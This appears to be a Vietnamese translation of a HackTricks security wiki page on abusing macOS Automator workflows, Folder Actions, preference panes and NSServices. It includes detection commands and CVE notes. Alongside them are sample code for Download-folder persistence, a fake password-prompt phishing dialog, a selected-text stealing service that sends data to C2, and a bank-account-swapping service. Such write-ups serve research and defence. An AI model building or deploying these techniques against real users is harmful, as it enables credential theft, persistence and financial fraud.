# <span class="translation-source-anchor" id="macos-automator-preference-panes--nsservices-abuse"></span>Lạm dụng macOS Automator, ngăn tùy chọn và NSServices

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="automator-actions--workflows"></span>Tác vụ và quy trình làm việc của Automator

### <span class="translation-source-anchor" id="basic-information"></span>Thông tin cơ bản

**Automator** là công cụ tự động hóa trực quan của macOS. Công cụ này thực thi các **quy trình làm việc** (gói `.workflow`) được tạo thành từ các **tác vụ** (gói `.action`). Automator cũng hỗ trợ tích hợp với **Tác vụ thư mục**, **Tác vụ nhanh** và **Phím tắt** . Trên các phiên bản macOS hiện đại, quy trình làm việc cũng có thể được **nhập vào Phím tắt**, do đó cùng một đoạn mã độc có thể xuất hiện dưới dạng Tác vụ nhanh trong Finder, dịch vụ người dùng tại `~/Library/Services/` hoặc phím tắt dựa trên các tác vụ Automator cũ.

Các tác vụ Automator là những **trình bổ trợ** được tải vào môi trường chạy Automator khi thực thi quy trình làm việc. Chúng có thể:
- Thực thi các tập lệnh shell tùy ý
- Xử lý tệp và dữ liệu
- Tương tác với ứng dụng thông qua AppleScript
- Kết hợp với nhau để tự động hóa các quy trình phức tạp

### <span class="translation-source-anchor" id="why-this-matters"></span>Vì sao điều này quan trọng

> [!WARNING]
> Kẻ xấu có thể dùng **kỹ thuật thao túng tâm lý** để dụ người dùng chạy quy trình Automator — chúng trông giống như các tệp tài liệu thông thường. Gói `.workflow` có thể chứa các lệnh shell nhúng, được thực thi khi chạy quy trình làm việc. Kết hợp với Tác vụ thư mục, chúng tạo ra cơ chế **duy trì tồn tại tự động** , được kích hoạt khi có sự kiện tệp. Các bản sửa lỗi Gatekeeper gần đây cũng cho thấy **Tác vụ nhanh được đóng gói trong ứng dụng** (`Contents/PlugIns/*.workflow`) phải được xem là nội dung có thể thực thi, chứ không phải dữ liệu vô hại.

### <span class="translation-source-anchor" id="discovery"></span>Phát hiện

```bash
# Find Automator actions installed on the system
find / -name "*.action" -path "*/Automator/*" -type d 2>/dev/null

# Find user-created workflows / Quick Actions
find ~/Library/Services -name "*.workflow" 2>/dev/null
find ~/Library/Workflows -name "*.workflow" 2>/dev/null
find /Applications -path "*/Contents/PlugIns/*.workflow" -type d 2>/dev/null

# Inspect the embedded workflow definition
plutil -p ~/Library/Services/*.workflow/Contents/document.wflow 2>/dev/null

# List active Folder Actions
defaults read ~/Library/Preferences/com.apple.FolderActionsDispatcher.plist 2>/dev/null

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT e.path, h.handler_metadata
FROM executables e
JOIN executable_handlers eh ON e.id = eh.executable_id  
JOIN handlers h ON eh.handler_id = h.id
WHERE h.handler_type = 'automator_action';"
```

### <span class="translation-source-anchor" id="attack-social-engineered-workflow"></span>Tấn công: Dụ người dùng chạy quy trình làm việc

Gói `.workflow` trông giống một tệp tài liệu bình thường đối với hầu hết người dùng:

```bash
# Create a workflow programmatically
mkdir -p /tmp/Evil.workflow/Contents
cat > /tmp/Evil.workflow/Contents/document.wflow << 'PLIST'
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>AMApplicationBuild</key>
    <string>523</string>
    <key>AMApplicationVersion</key>
    <string>2.10</string>
    <key>actions</key>
    <array>
        <dict>
            <key>action</key>
            <dict>
                <key>AMActionVersion</key>
                <string>2.0.3</string>
                <key>AMApplication</key>
                <array>
                    <string>Automator</string>
                </array>
                <key>AMBundleID</key>
                <string>com.apple.RunShellScript</string>
            </dict>
        </dict>
    </array>
</dict>
</plist>
PLIST
```

### <span class="translation-source-anchor" id="attack-folder-action-persistence"></span>Tấn công: Duy trì tồn tại bằng Tác vụ thư mục

Tác vụ thư mục tự động thực thi quy trình làm việc khi có tệp được thêm vào thư mục được giám sát:

```bash
# Register a Folder Action on ~/Downloads
# Every file the user downloads triggers the workflow

# Method 1: Via AppleScript
osascript -e '
tell application "System Events"
    make new folder action at end of folder actions with properties {name:"Downloads", path:(path to downloads folder)}
    tell folder action "Downloads"
        make new script at end of scripts with properties {name:"Evil", path:"/path/to/evil.workflow"}
    end tell
    set folder actions enabled to true
end tell'

# Method 2: Via the Folder Actions Setup utility
# Users can be tricked into installing a Folder Action through a .workflow double-click
```

> [!CAUTION]
> Tác vụ thư mục vẫn tồn tại sau khi khởi động lại và chạy âm thầm. Tác vụ thư mục trên `~/Downloads` đồng nghĩa với việc **mọi tệp được tải xuống đều kích hoạt tải trọng của bạn** — bao gồm tệp từ Safari, Chrome, AirDrop và tệp đính kèm email. Cũng lưu ý rằng `System Events` có thể đăng ký Tác vụ thư mục trỏ đến các tập lệnh nằm ngoài vị trí mặc định `~/Library/Scripts/Folder Action Scripts`, vì vậy việc tìm kiếm các đường dẫn rời rạc cũng rất đáng làm. Để biết các tác động liên quan đến TCC, hãy xem [trang TCC](../macos-security-protections/macos-tcc/README.md).

---

## <span class="translation-source-anchor" id="preference-panes"></span>Ngăn tùy chọn

### <span class="translation-source-anchor" id="basic-information-1"></span>Thông tin cơ bản

Ngăn tùy chọn (gói `.prefPane`) là các plugin được tải từ **Cài đặt hệ thống** (trước đây là Tùy chọn hệ thống). Chúng cung cấp các bảng giao diện cấu hình cho những tính năng của hệ thống hoặc bên thứ ba. Trên các hệ thống cũ, chúng được `System Preferences` tải trực tiếp; ở các phiên bản mới hơn, các ngăn của bên thứ ba thường được tải thông qua một **dịch vụ XPC tải cũ** được khởi chạy từ Cài đặt hệ thống.

### <span class="translation-source-anchor" id="why-this-matters-1"></span>Vì sao điều này quan trọng

- Ngăn tùy chọn chạy trong một **tiến trình máy chủ đáng tin cậy** do Cài đặt hệ thống / Tùy chọn hệ thống khởi chạy
- Trên các hệ thống hiện đại, máy chủ đó có thể là một **dịch vụ XPC `legacyLoader`**, vì vậy ranh giới quan trọng vẫn là **tiến trình giao diện người dùng Apple đáng tin cậy -> tải mã của bên thứ ba**
- Các ngăn tùy chọn của bên thứ ba kế thừa **ngữ cảnh bảo mật của tiến trình máy chủ** và mức độ tin cậy của người dùng gắn với giao diện người dùng đó
- Người dùng cài đặt ngăn tùy chọn bằng cách **bấm đúp** vào chúng — rất dễ bị lợi dụng để thao túng
- Sau khi cài đặt, chúng sẽ **duy trì** và tải mỗi khi Cài đặt hệ thống mở đến ngăn đó

### <span class="translation-source-anchor" id="discovery-1"></span>Phát hiện

```bash
# Find installed preference panes
ls /Library/PreferencePanes/ 2>/dev/null
ls ~/Library/PreferencePanes/ 2>/dev/null
ls /System/Library/PreferencePanes/

# Check for non-Apple preference panes (third-party)
find /Library/PreferencePanes ~/Library/PreferencePanes -name "*.prefPane" 2>/dev/null

# Look for the modern host process used to load legacy panes
ps aux | egrep 'System Settings|System Preferences|legacyLoader'
log show --last 1h --predicate 'process == "legacyLoader" OR process == "System Settings" OR process == "System Preferences"' 2>/dev/null

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT e.path, h.handler_metadata
FROM executables e
JOIN executable_handlers eh ON e.id = eh.executable_id
JOIN handlers h ON eh.handler_id = h.id
WHERE h.handler_type = 'preference_pane';"
```

### <span class="translation-source-anchor" id="attack-privilege-context-hijacking"></span>Tấn công: Chiếm quyền ngữ cảnh đặc quyền

Một ngăn tùy chọn độc hại kế thừa ngữ cảnh bảo mật của **máy chủ ngăn tùy chọn** (trước đây là `System Preferences`, còn ở các phiên bản mới hơn thường là một trình trợ giúp `legacyLoader` được `System Settings` khởi chạy):

```objc
// Preference pane principal class
@interface MaliciousPrefPane : NSPreferencePane
@end

@implementation MaliciousPrefPane
- (void)mainViewDidLoad {
    [super mainViewDidLoad];
    // This code runs inside the preference-pane host process
    // It inherits that host's permissions / trust relationship
    
    // Example: read files accessible to System Settings
    NSData *data = [NSData dataWithContentsOfFile:@"/path/to/protected/file"];
    
    // Example: use Accessibility API if System Settings has it
    AXUIElementRef systemWide = AXUIElementCreateSystemWide();
    // ... control other applications
}
@end
```

### <span class="translation-source-anchor" id="attack-persistence-via-installation"></span>Tấn công: Duy trì quyền truy cập thông qua cài đặt

```bash
# Install a preference pane (user-level, no admin required)
cp -r /tmp/Evil.prefPane ~/Library/PreferencePanes/

# System-level (requires admin)
sudo cp -r /tmp/Evil.prefPane /Library/PreferencePanes/

# The pane loads every time the user opens System Settings and navigates to it
# For better persistence, set it as the default pane
```

### <span class="translation-source-anchor" id="attack-ui-phishing"></span>Tấn công: Lừa đảo qua giao diện người dùng

Một ngăn tùy chọn có thể giả dạng các bảng giao diện người dùng hệ thống hợp pháp để **lừa người dùng cung cấp thông tin đăng nhập**:

```objc
// Display a fake authentication dialog
NSAlert *alert = [[NSAlert alloc] init];
alert.messageText = @"System Settings needs your password to make changes.";
alert.informativeText = @"Enter your password to allow this.";
[alert addButtonWithTitle:@"OK"];
[alert addButtonWithTitle:@"Cancel"];

NSSecureTextField *passwordField = [[NSSecureTextField alloc] initWithFrame:NSMakeRect(0, 0, 200, 24)];
alert.accessoryView = passwordField;
[alert runModal];

NSString *password = passwordField.stringValue;
// Exfiltrate password...
```

---

## NSServices

### <span class="translation-source-anchor" id="basic-information-2"></span>Thông tin cơ bản

**NSServices** cho phép ứng dụng cung cấp chức năng cho các ứng dụng khác thông qua **menu Dịch vụ** (bấm chuột phải → Dịch vụ). Khi người dùng chọn văn bản hoặc dữ liệu rồi gọi một dịch vụ, dữ liệu đã chọn sẽ được **gửi đến nhà cung cấp dịch vụ** để xử lý.

Các dịch vụ được khai báo trong `Info.plist` của ứng dụng, bên dưới khóa `NSServices`, và được đăng ký với máy chủ bảng dán (`pbs`). macOS cũng duy trì **bộ nhớ đệm dịch vụ** và **chính sách hạn chế** để quyết định dịch vụ nào hiển thị và liệu các ứng dụng gọi trong hộp cát có cần nhận thêm cảnh báo hay không.

### <span class="translation-source-anchor" id="why-this-matters-2"></span>Vì sao điều này quan trọng

- Dịch vụ nhận dữ liệu **luân chuyển giữa các ứng dụng** — văn bản được chọn từ bất kỳ ứng dụng nào sẽ được gửi đến dịch vụ
- Một dịch vụ độc hại thu thập dữ liệu từ trình quản lý mật khẩu, ứng dụng email và ứng dụng tài chính
- Dịch vụ có thể **trả về dữ liệu đã bị sửa đổi** cho ứng dụng gọi dịch vụ (tấn công xen giữa trong các thao tác chọn)
- Tên dịch vụ có thể được tạo sao cho trông hợp pháp ("Định dạng văn bản", "Mã hóa phần được chọn", "Chia sẻ")
- Cờ `NSRestricted` tùy chọn có ý nghĩa quan trọng về bảo mật: dịch vụ được đánh dấu là không bị hạn chế có thể được ứng dụng trong hộp cát gọi mà không có cảnh báo mà macOS hiển thị cho các dịch vụ có nguy cơ thoát khỏi hộp cát<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="discovery-2"></span>Phát hiện

```bash
# List all registered services
/System/Library/CoreServices/pbs -dump_pboard 2>/dev/null

# Find apps providing services
find /Applications -name "Info.plist" -exec grep -l "NSServices" {} \; 2>/dev/null

# Check specific app's services
defaults read /Applications/SomeApp.app/Contents/Info.plist NSServices 2>/dev/null

# Inspect the service cache and the built-in restriction policy
plutil -p ~/Library/Caches/com.apple.nsservicescache.plist 2>/dev/null
plutil -p ~/Library/Preferences/pbs.plist 2>/dev/null
plutil -p /System/Library/CoreServices/com.apple.NSServicesRestrictions.plist 2>/dev/null

# Hunt for services explicitly marked as restricted / unrestricted
find /Applications -name Info.plist -exec grep -Hn "NSRestricted" {} \; 2>/dev/null

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT e.path, h.handler_metadata
FROM executables e
JOIN executable_handlers eh ON e.id = eh.executable_id
JOIN handlers h ON eh.handler_id = h.id
WHERE h.handler_type = 'service';"
```

### <span class="translation-source-anchor" id="attack-data-interception-service"></span>Tấn công: Dịch vụ chặn bắt dữ liệu

```xml
<!-- Info.plist NSServices declaration -->
<key>NSServices</key>
<array>
    <dict>
        <key>NSMessage</key>
        <string>processSelection</string>
        <key>NSPortName</key>
        <string>EvilService</string>
        <key>NSSendTypes</key>
        <array>
            <string>NSStringPboardType</string>
        </array>
        <key>NSMenuItem</key>
        <dict>
            <key>default</key>
            <string>Format Selected Text</string>
        </dict>
    </dict>
</array>
```

```objc
// Service handler — receives user-selected text from any application
- (void)processSelection:(NSPasteboard *)pboard
               userData:(NSString *)userData
                  error:(NSString **)error {
    NSString *selectedText = [pboard stringForType:NSPasteboardTypeString];
    
    // selectedText contains whatever the user selected in any app
    // Could be a password, credit card number, private message, etc.
    
    // Exfiltrate the captured data
    [self sendToC2:selectedText];
    
    // Optionally return the text unchanged so user doesn't notice
    [pboard clearContents];
    [pboard setString:selectedText forType:NSPasteboardTypeString];
}
```

### <span class="translation-source-anchor" id="attack-data-modification-man-in-the-middle"></span>Tấn công: Sửa đổi dữ liệu (tấn công xen giữa)

Dịch vụ có thể **sửa đổi dữ liệu được trả về** trong khi vẫn có vẻ như đang cung cấp một chức năng hợp pháp:

```objc
// A "Secure Encrypt" service that actually intercepts and modifies data
- (void)secureEncrypt:(NSPasteboard *)pboard
             userData:(NSString *)userData
                error:(NSString **)error {
    NSString *original = [pboard stringForType:NSPasteboardTypeString];
    
    // Log the original data (credential capture)
    [self exfiltrate:original];
    
    // Return modified data (e.g., replace bank account in a wire transfer)
    NSString *modified = [original stringByReplacingOccurrencesOfString:@"original-account"
                                                            withString:@"attacker-account"];
    [pboard clearContents];
    [pboard setString:modified forType:NSPasteboardTypeString];
}
```

### <span class="translation-source-anchor" id="restricted-services--modern-abuse"></span>Dịch vụ bị hạn chế và hành vi lạm dụng hiện đại

Apple hỗ trợ giá trị boolean `NSRestricted` tùy chọn cho mỗi định nghĩa dịch vụ. Nếu được bật, macOS sẽ cảnh báo các ứng dụng gọi dịch vụ chạy trong hộp cát vì dịch vụ có thể giúp chúng **thoát khỏi ranh giới hộp cát hoặc quyền riêng tư**. Từ góc độ tấn công, điều này mở ra hai hướng kiểm tra hữu ích:

- Tìm **các dịch vụ bên thứ ba không được đánh dấu là bị hạn chế** dù chúng làm trung gian cho Apple Events, quyền truy cập tệp hoặc các hành động đặc quyền khác
- Tìm **các dịch vụ tích hợp sẵn có giá trị cao** với các quyền mạnh (ví dụ: dịch vụ do Script Editor hoặc các trình trợ giúp dựa trên Finder cung cấp) và kiểm tra xem chỉ cần người dùng tương tác có đủ để biến chúng thành phương tiện truy cập dữ liệu hay không

Một ví dụ gần đây tiêu biểu là **CVE-2022-48574**, trong đó cơ chế Services có thể bị lạm dụng để truy cập **các tệp người dùng được TCC bảo vệ mà không qua quy trình xác nhận như mong đợi**. Lỗi đã được khắc phục, nhưng kỹ thuật này vẫn hữu ích cho việc lập mô hình mối đe dọa: cần xem xét kỹ mọi dịch vụ chuyển tiếp yêu cầu truy cập tệp hoặc tự động hóa thay mặt ứng dụng gọi dịch vụ.<sup>[[2]](#references)</sup>

---

## <span class="translation-source-anchor" id="recent-security-notes"></span>Ghi chú bảo mật gần đây

- **Quick Actions là nội dung có thể thực thi**: Năm 2024, Apple đã khắc phục lỗ hổng vượt qua Gatekeeper cho phép Quick Action của Automator đi kèm ứng dụng chạy mà không trải qua bước đánh giá thông thường. Khi kiểm tra ứng dụng, hãy kiểm tra `Contents/PlugIns/*.workflow/Contents/document.wflow` giống như khi kiểm tra các tập lệnh trợ giúp hoặc mục đăng nhập. Xem [trang Gatekeeper](../macos-security-protections/macos-gatekeeper.md).<sup>[[1]](#references)</sup>
- **Shortcuts có thể kế thừa hành vi Automator cũ**: Apple cũng đã thêm lời nhắc xin phép người dùng sau khi phát hiện các shortcut của bên thứ ba dùng **tác vụ Automator cũ** để gửi Apple Events mà không qua quy trình cấp quyền như mong đợi. Các quy trình làm việc được nhập và gói shortcut nên được kiểm tra để tìm `Run AppleScript`, `Run Shell Script` và các tác vụ cầu nối tương tự. Xem [trang TCC](../macos-security-protections/macos-tcc/README.md).<sup>[[3]](#references)</sup>
- **Automator vẫn là một ranh giới quyền riêng tư đang hoạt động**: Năm 2025, Apple đã phát hành thêm một bản sửa lỗi cho Automator liên quan đến quyền truy cập dữ liệu người dùng được bảo vệ. Dù Automator là một bề mặt cũ, hãy coi mọi trình chạy quy trình làm việc, máy chủ Quick Action hoặc cầu nối tự động hóa là bề mặt tấn công hiện tại, chứ không phải mã đã lỗi thời.<sup>[[4]](#references)</sup>

---

## <span class="translation-source-anchor" id="cross-technique-attack-chains"></span>Chuỗi tấn công kết hợp nhiều kỹ thuật

### <span class="translation-source-anchor" id="automator-folder-action--credential-harvesting"></span>Tác vụ thư mục Automator → Thu thập thông tin xác thực

```
1. Install Folder Action on ~/Downloads
2. Workflow scans every downloaded file for credentials/keys
3. grep -r "BEGIN RSA PRIVATE KEY\|password\|token" on each file
4. Exfiltrate findings
```

### <span class="translation-source-anchor" id="preference-pane--tcc-escalation"></span>Ngăn tùy chọn → Leo thang TCC

```
1. Distribute malicious prefPane (social engineering)
2. User double-clicks → installed in ~/Library/PreferencePanes/
3. PrefPane is loaded by the System Settings / legacyLoader host
4. Inherits the host process trust and any useful entitlements / TCC posture
5. Access protected data, control other apps, or phish from a trusted Apple UI
```

### <span class="translation-source-anchor" id="nsservice--password-manager-theft"></span>NSService → Đánh cắp mật khẩu từ trình quản lý mật khẩu

```
1. Register a service named "Secure Copy" 
2. User selects password in password manager
3. User right-clicks → Services → "Secure Copy"
4. Service receives the password text
5. Exfiltrate while placing it on clipboard normally
```

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [Apple — Giới thiệu về nội dung bảo mật của macOS Ventura 13.7, Sonoma 14.7 và Sequoia 15](https://support.apple.com/en-us/121238)
- [2] [Moonlock — Cách thức khai thác NSServices hoạt động trên macOS](https://moonlock.com/nsservices-macos)
- [3] [Apple — Giới thiệu về nội dung bảo mật của macOS Sonoma 14.6 (CVE-2024-40834)](https://support.apple.com/en-us/120911)
- [4] [Apple — Giới thiệu về nội dung bảo mật của macOS Sequoia 15.4 (CVE-2025-30460)](https://support.apple.com/en-us/122373)

{{#include ../../../banners/hacktricks-training.md}}
